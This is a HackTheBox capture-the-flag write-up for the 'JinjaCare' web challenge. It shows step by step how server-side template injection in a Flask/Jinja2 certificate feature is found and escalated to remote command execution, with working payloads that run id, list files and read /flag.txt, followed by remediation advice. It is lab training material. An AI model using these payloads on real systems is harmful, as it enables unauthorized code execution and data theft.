# 🩺 JinjaCare — HackTheBox Writeup

> **Category:** Web **Difficulty:** _fill in (Easy / Medium / Hard)_ **Platform:** [HackTheBox](https://www.hackthebox.com/)

---

## 📋 Overview

JinjaCare is a web challenge themed around a healthcare/appointment platform built with **Flask** and the **Jinja2** templating engine. The core vulnerability revolves around **Server-Side Template Injection (SSTI)**, allowing an attacker to break out of the template sandbox and achieve remote code execution to read the flag.

|Info|Detail|
|---|---|
|Target|JinjaCare web app|
|Stack|Flask / Jinja2|
|Vulnerability class|Server-Side Template Injection (SSTI)|
|Goal|Obtain `flag.txt`|

---

## 🔍 Step 1 — Reconnaissance

Started the instance and browsed to the landing page to understand the app's functionality — appointment booking, user profile, feedback forms, etc.

![](screenshots/Pasted%20image%2020260910220233.png)

Mapped out the visible routes/functionality:

- `/` — home page
- `/appointment` — _(fill in actual routes)_
- `/feedback` — _(fill in actual routes)_

![](screenshots/Pasted%20image%2020260910224857.png)


---
## Step 2 — Authenticating to the Website
After some reconnaissance I found that we need to create the account to use the application as normal user. Register on the website to login to dashboard.

![](screenshots/Pasted%20image%2020260910221114.png)

Login to your account with your set credentials. You will land to the following dashboard.

![](screenshots/Pasted%20image%2020260910221206.png)

## 🧪 Step 3 — Identifying the Injection Point

While testing I found that the username is printed directly to the certificate

![](screenshots/Pasted%20image%2020260910221543.png)

There is also the option to change the name on 'Profile Info' tab. On the name field i injected the test SSTI payload.
**Test payload:**

```
{{7*7}}
```

If the field is vulnerable to SSTI, the app renders `49` instead of the literal string.

![](screenshots/Pasted%20image%2020260910221836.png)

Save the changes and download the certificate again.

![](screenshots/Pasted%20image%2020260910222040.png)

✅ Confirmed: the input is being evaluated server-side as a Jinja2 expression.

---

## 🧠 Step 4 — Understanding the Payload — `{{7*7}}` → `49`

**The vulnerability:** user input is inserted directly into a Jinja2 template **before** rendering (e.g. via `render_template_string()`), instead of being passed safely as a variable.

**Safe (normal) way:**

```python
render_template('page.html', name=user_input)   # input is just a value
```

**Vulnerable way (JinjaCare):**

```python
render_template_string("Hello, " + user_input)   # input becomes part of the template
```

So submitting `{{7*7}}` makes the server build:

```
Hello, {{7*7}}
```

Jinja2 sees `{{ }}` and treats its contents as a **Python expression to execute**, not plain text. It evaluates `7*7` using real Python arithmetic → `49` → inserts it into the response:

```
Hello, 49
```

### Why this confirms SSTI (not just XSS)

- If it were only unescaped output (XSS), you'd get back the literal string `{{7*7}}`.
- Getting `49` proves the input was **parsed and executed server-side** as template code — inside Jinja2's engine, which has access to Python's full object model (`__class__`, `__globals__`, etc).

This is what makes escalation to RCE possible in the next step.

---

## Step 5 — Building the SSTI → RCE Payload

After some research about SSTI on Jinja i found a direct payload that can execute the commands on the remote server. It pivots through a Jinja2 **built-in global** (`cycler`) to reach its `__globals__`, where the `os` module was already imported and accessible.

**Payload:**

```jinja2
{{ cycler.__init__.__globals__.os.popen('id').read() }}
```

![](screenshots/Pasted%20image%2020260910223159.png)

`BOOM!` We just executed the id command on the remote server. (Download the fresh certificate again to see the output).

![](screenshots/Pasted%20image%2020260910223632.png)

`cycler` is always available in Jinja2's rendering context by default, so no prior enumeration of subclasses or index-guessing was required. Its `__init__` constructor exposes `__globals__` — the global namespace of the module it was defined in — which already has `os` imported, giving direct access to `os.popen()` for command execution.

## 🏁 Step 5 — Capturing the Flag

With command execution confirmed, I used this payload to list the directories/files on the system.

```jinja2
{{ cycler.__init__.__globals__.os.popen('ls /').read() }}
```

Found the flag.txt file

![](screenshots/Pasted%20image%2020260910223943.png)

Use the following payload to get the flag. 

```jinja2
{{ cycler.__init__.__globals__.os.popen('cat /flag.txt').read() }}
```

![](screenshots/Pasted%20image%2020260910224608.png)

---

## 🛡️ Root Cause & Remediation

**Root cause:** User-controlled input was passed directly into `render_template_string()` (or similar Jinja2 rendering call) without sanitization, allowing template syntax to be evaluated server-side.

**Recommendations:**

- Never render user input as a template — treat it strictly as **data**, not **code**.
- Use `render_template()` with fixed template files and pass user data as variables instead of `render_template_string()`.
- If dynamic templating is unavoidable, use a **sandboxed environment** (e.g. Jinja2's `SandboxedEnvironment`) — though sandbox escapes are still a known risk.
- Apply strict input validation/allow-listing rather than blacklisting dangerous keywords.

---

## 📚 Key Takeaways

- 🔑 SSTI in Flask/Jinja2 often starts with a simple `{{7*7}}` probe.
- 🔑 Blacklist-based filters are frequently bypassable through Python's object model (`__mro__`, `__subclasses__`, `__globals__`).
- 🔑 Full RCE is achievable purely through template expressions — no need for traditional command injection syntax.

---

## 🔗 References

- [PayloadsAllTheThings — Server Side Template Injection](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Server%20Side%20Template%20Injection)
- [Jinja2 Documentation](https://jinja.palletsprojects.com/)

---

_Writeup by: mohibilyass_